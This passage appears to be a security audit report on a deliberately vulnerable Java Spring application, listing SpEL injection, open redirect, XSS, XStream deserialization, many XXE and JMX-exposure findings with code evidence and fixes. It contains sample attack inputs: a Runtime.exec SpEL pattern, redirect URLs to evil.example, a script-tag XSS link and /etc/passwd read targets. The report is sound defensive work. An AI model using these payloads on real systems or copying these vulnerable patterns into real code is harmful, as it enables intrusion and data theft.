return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The raw, unvalidated HTTP parameter `value` is parsed directly as a Spring Expression Language expression and evaluated with the default (full-featured) evaluation context. An attacker can supply a SpEL expression that references `T(java.lang.Runtime)` and invokes `exec(...)`, achieving arbitrary command execution on the server. The endpoint is exposed via `@RequestMapping("/spel/vuln1")` with no authentication or authorization, and the response body reflects the evaluation result, giving the attacker direct feedback.

### [CRITICAL] SpEL injection leading to arbitrary code execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```java
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: The user-controlled `value` is parsed with `TemplateParserContext` and evaluated against a full `StandardEvaluationContext`, which permits type references (`T(...)`), method calls, and static access. A crafted payload (e.g., the `#{T(java.lang.Runtime).getRuntime().exec(...)}` pattern documented in the class comment) executes arbitrary commands in the application's JVM/process. The `/spel/vuln2` endpoint is unauthenticated and returns the result, enabling blind or reflected exploitation.

Note: the `/spel/sec` endpoint (lines 47-54) uses `SimpleEvaluationContext.forReadOnlyDataBinding().build()`, which disables type references and method invocation; it is the intended remediated variant and is not reported as vulnerable. The two `vuln` endpoints should be removed or replaced with the read-only-binding pattern before this code is deployed anywhere.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open redirect via Spring redirect view in `/redirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` is concatenated directly into the view name. Spring's `RedirectView` interprets everything after `redirect:` as the target and issues a redirect to it, so a request such as `/urlRedirect/redirect?url=https://evil.example/phish` (or a protocol-relative `//evil.example`) sends the victim to an attacker-controlled site. The application issues the redirect from its own trusted origin, enabling phishing/credential harvesting and link-based attacks. This endpoint is unauthenticated and unrestricted.

### [MEDIUM] Open redirect via manually set `Location` header in `/setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `Location` header is set to the raw, unvalidated `url` parameter. Any request to `/urlRedirect/setHeader?url=https://evil.example/...` makes the application issue a 301 redirect to an attacker-controlled destination (a permanent redirect, which browsers may cache). This is an unauthenticated open redirect usable for phishing and credential theft.

### [MEDIUM] Open redirect via `response.sendRedirect()` in `/sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect()` is called with the raw user-supplied `url`, producing an unauthenticated 302 redirect to any attacker-controlled URL. This is a textbook open redirect (CWE-601) from a trusted origin.

### [MEDIUM] Internal forward to attacker-controlled path in `/forward`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-284
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The attacker controls the forward target path. Servlet filters (including Spring Security's `springSecurityFilterChain`, which is registered for `REQUEST` dispatch only) do not re-run for `FORWARD` dispatches, so forwarding to an internal, normally protected path (e.g. `/urlRedirect/forward?url=/admin/...`) can serve internal resources without re-applying the authorization checks that protect them. The `catch (Exception e) { e.printStackTrace(); }` also leaks internal stack traces to the response/logs and swallows the failure, leaving the endpoint in an unpredictable state. The claimed "safe" behavior (path-only forwarding) does not prevent access to internal resources that the normal request pipeline would gate.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded `xss` parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no output encoding. Because the method returns a String via `@ResponseBody`, Spring's `StringHttpMessageConverter` content-negotiates the response type (browsers send `Accept: text/html,...`), so the payload is served as `text/html` and rendered by the browser. An attacker can craft a link such as `/xss/reflect?xss=<script>alert(1)</script>` that executes arbitrary JavaScript in the victim's session (e.g., stealing cookies, performing actions as the user).

### [HIGH] Stored XSS via cookie-backed payload echoed unencoded
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
and
```
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: `/stored/store` persists the attacker-supplied `xss` value into a cookie without validation or encoding, and `/stored/show` reads that cookie and returns it verbatim as the response body. An attacker who lures a victim to `/xss/stored/store?xss=<script>alert(1)</script>` plants the payload in the victim's browser; when the victim later requests `/stored/show`, the stored payload is rendered as HTML, executing arbitrary JavaScript in the victim's context. This is a persistent (stored) XSS surviving across requests via the cookie.

### [LOW] Cookie set without HttpOnly/Secure/SameSite attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The `xss` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (`document.cookie`), so any script execution in the page (including the stored XSS payload itself, or any other injected script) can exfiltrate the cookie value. The cookie is also sent over plain HTTP and is not restricted to same-site requests.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unrestricted XStream deserialization of attacker-controlled XML
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body and passes it directly to `XStream.fromXML()` while explicitly granting `AnyTypePermission.ANY`. This disables XStream’s type restrictions, allowing arbitrary classes reachable on the classpath to be instantiated/deserialized from attacker-controlled XML. Depending on the available gadget chain, this can lead to remote code execution or other server-side compromise. Updating XStream to 1.4.11 does not fix the issue because the explicit `AnyTypePermission.ANY` override defeats the patched security behavior.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via XMLReader (`/xmlReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The raw request body is parsed by a default SAX XMLReader with no restrictions on DTDs or external entities. An attacker can submit an XML payload with a DOCTYPE declaring an external entity (e.g., `file:///etc/passwd`) and the parser will resolve and expose it.

### [HIGH] XXE via SAXBuilder (`/SAXBuilder/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The jdom2 SAXBuilder is constructed without disabling external entities/DTDs and parses attacker-controlled XML, allowing external entity resolution and file disclosure.

### [HIGH] XXE via SAXReader (`/SAXReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader parses untrusted XML without disabling external entities or DTDs, enabling XXE file read/SSRF.

### [HIGH] XXE via SAXParser (`/SAXParser/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory settings allow external general/parameter entities, so an attacker-controlled DOCTYPE causes the parser to fetch attacker-chosen URLs/files.

### [HIGH] XXE via Digester (`/Digester/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester parses attacker-controlled XML with default settings (external entities enabled), enabling XXE.

### [HIGH] XXE via DocumentBuilder (`/DocumentBuilder/vuln`) — with response reflection
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: No features are disabled on the factory, so external entities are resolved. Critically, the parsed node names/values are returned in the HTTP response body (`buf.append(... node.getTextContent())`), so an attacker can directly exfiltrate local files (e.g., `/etc/passwd`) through the response rather than relying on blind XXE.

### [HIGH] XXE via XInclude (`/DocumentBuilder/xinclude/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is enabled without disabling external entities/DTDs, so attacker-controlled XML can include arbitrary local files or remote resources, with contents surfaced via `response(...)` logging/parsing.

### [HIGH] XXE via XMLReader (`/XMLReader/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Same default-settings XXE as the SAXParser endpoint; the XMLReader is never configured to disable DTDs or external entities.

### [HIGH] XXE via DocumentHelper (`/DocumentHelper/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's DocumentHelper.parseText parses attacker-controlled XML with external entities enabled (the comment even notes the fix requires upgrading dom4j), enabling XXE.

### [HIGH] XXE via xmlbeam `@XBRead` binding (`/xmlbeam/vuln`)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
```
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The endpoint binds an attacker-controlled XML body to the UserPayload projection via the xmlbeam library's XPath-based reader (CVE-2018-1259). The underlying XML parsing is not hardened against external entities, so a malicious XML payload with a DOCTYPE/external entity can trigger XXE file disclosure.

Note: the sibling `/sec` endpoints (e.g., `/xmlReader/sec`, `/SAXParser/sec`, `/DocumentBuilder/Sec`) correctly set `disallow-doctype-decl` and disable external entities, and are not vulnerable. The "vuln" endpoints above are the exploitable ones.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via untrusted XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and directly instantiates an `XSSFWorkbook` from its stream with no XML parser hardening. With vulnerable Apache POI versions (3.10 or below, per the file's own comment; and DoS via entity expansion up to 3.14), the underlying XML parser resolves external entities and external DTDs embedded in the OOXML parts (e.g., `xl/workbook.xml`, `xl/sharedStrings.xml`). An attacker can upload a crafted `.xlsx` containing a malicious DTD to read arbitrary local files (e.g., `/etc/passwd`, application config/secrets), exfiltrate internal data, or trigger XML entity-expansion denial-of-service. The response body (`sbResult.toString()`) is returned to the caller, making exfiltration straightforward. Fix by upgrading to POI 3.15+ (which disables external entities by default) and/or explicitly configuring the parser (`XSSFWorkbook` with a hardened `XMLReader` / `setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` etc.), plus validating/sanitizing the uploaded file.

_No other vulnerabilities found._

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML external entity injection via xlsx-streamer in multipart upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint accepts an attacker-controlled XLSX file and hands its stream directly to `StreamingReader` without disabling external entities or restricting the parser. With vulnerable xlsx-streamer versions (the file itself notes the fix is updating to 2.1.0 or above), a malicious workbook containing external entities in `xl/workbook.xml` can be used to read local files, trigger outbound requests/SSRF, or cause denial of service. The `main` method is not remotely reachable; the exploitable path is the POST endpoint.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml

### [MEDIUM] Unauthenticated JMX configuration exposure via `<jmxConfigurator/>`
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
    <jmxConfigurator/>
```
- **Explanation**: This registers logback's MBeans (e.g., `LoggerContext`, `Logger`, `Appender`, `TurboFilter`) in the JMX registry without any authentication or authorization. Anyone who can reach the JVM's JMX MBean server — locally via `jconsole`/`jvisualvm`, or remotely if JMX remote access (RMI/JMX over network) is enabled on the deployment — can read and mutate logger configuration at runtime: change log levels, attach/detach appenders, and manipulate logging behavior. In environments where remote JMX is enabled, this can be leveraged to redirect or suppress logging, leak sensitive data into logs, or otherwise alter application behavior. The JMX configurator should be removed (or the JMX service restricted/disabled) in production; it is intended for development debugging only.

_Note: the console appender pattern itself (`%msg`) is not a vulnerability on its own; log-injection risk depends on what the application logs, not on this file._
